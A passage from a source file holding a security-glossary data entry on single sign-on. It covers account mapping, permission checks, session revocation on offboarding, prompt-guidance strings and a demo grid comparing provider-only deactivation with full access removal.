    definition: "Single sign-on lets several apps rely on a login with a trusted identity provider, the service that checks who someone is. Each app still decides which account the person belongs to and what they can do. Disabling a login at the provider can leave existing app sessions active. Plan how each app will match accounts, check permissions and end access when someone leaves.",
    voiceLineage: {
      primaryVoice: "OWASP · Single sign-on",
      voiceId: "owasp-security-engineering",
      traditionNote: "Application security treats proving identity, granting permissions and ending access as separate responsibilities."
    },
    typicalValues: [
      "Use OpenID Connect or SAML for federated sign-in when supported by the provider and app.",
      "For OpenID Connect, use the verified issuer and subject together as the external account identifier.",
      "Give each app an explicit session expiry policy and a way to revoke active sessions.",
      "Require an active account and the appropriate permissions for each protected action."
    ],
    implementationNotes: [
      "Register the app with the trusted identity provider and configure its allowed sign-in callback addresses.",
      "Use a maintained authentication library to validate the provider's response, including its issuer, intended audience and expiry.",
      "Map the verified external identity to a local account and check membership in the requested workspace.",
      "Create an app session and enforce current permissions on the server for each protected action.",
      "Connect account deactivation to local access removal and session revocation. Test both new sign-ins and existing sessions after offboarding."
    ],
    antiPatterns: [
      "Linking accounts by email alone can attach a reassigned address to the wrong account.",
      "Granting workspace access to everyone who signs in can expose data to people outside the workspace.",
      "Disabling only the provider account can leave existing app sessions usable.",
      "Keeping permissions unchanged for the entire session can preserve access after a role change."
    ],
    triggerPhrases: [
      "let employees log in once across all our apps",
      "add company SSO to our SaaS",
      "how to map SSO users to existing accounts",
      "does SSO handle user permissions",
      "former employee still logged in after account disabled",
      "sign users out of every connected app"
    ],
    companionTerms: ["session-fixation-cookie-flags", "rbac-abac-rebac-authorization", "multi-factor-authentication"],
    relatedTerms: [
      "jwt-validation-revocation-pitfalls",
      "oauth2-pkce-token-rotation",
      "idor-bola-object-level-authz",
      "least-privilege-data-access"
    ],
    promptRule: "Validate the provider response, map a stable identity to a local account and enforce app permissions separately. Revoke existing app sessions during offboarding and test that access ends.",
    promptAvoid: "email-only account matching, treating sign-in as permission, or assuming provider deactivation ends every app session",
    demoConfig: {
      archetype: "matrix-grid-explorer",
      caption: "Maya had access to both apps before leaving the company. Compare disabling her provider account alone with also removing local access and revoking both app sessions.",
      rowLabels: ["Reports", "Support"],
      colLabels: ["New SSO login", "Existing session"],
      colorScale: "status",
      modes: [
        {
          id: "provider-only",
          label: "Disable provider account only",
          cells: [
            [
              {
                value: 0,
                display: "Blocked",
                detail: "The provider refuses a new login for Maya.",
                state: "active"
              },
              {
                value: 1,
                display: "Allowed",
                detail: "Reports still accepts Maya's existing session and local permissions.",
                state: "warn"
              }
            ],
            [
              {
                value: 0,
                display: "Blocked",
                detail: "The provider refuses a new login for Maya.",
                state: "active"
              },
              {
                value: 1,
                display: "Allowed",
                detail: "Support still accepts Maya's existing session and local permissions.",
                state: "warn"
              }
            ]
          ],
          summaryReadout: {
            label: "Apps still accessible",
            value: "2 of 2"
          }
        },
        {
          id: "complete-offboarding",
          label: "Remove app access and revoke sessions",
          cells: [
            [
              {
                value: 0,
                display: "Blocked",
                detail: "Maya's provider account remains disabled.",
                state: "active"
              },
              {
                value: 0,
                display: "Blocked",
                detail: "Reports revoked the session and removed Maya's access.",
                state: "active"
              }
            ],
            [
              {
                value: 0,
                display: "Blocked",
                detail: "Maya's provider account remains disabled.",
                state: "active"
              },
              {
                value: 0,
                display: "Blocked",
                detail: "Support revoked the session and removed Maya's access.",
                state: "active"
              }
            ]
          ],
          summaryReadout: {
            label: "Apps still accessible",
            value: "0 of 2"
          }
        }
      ]
    }
  }
];
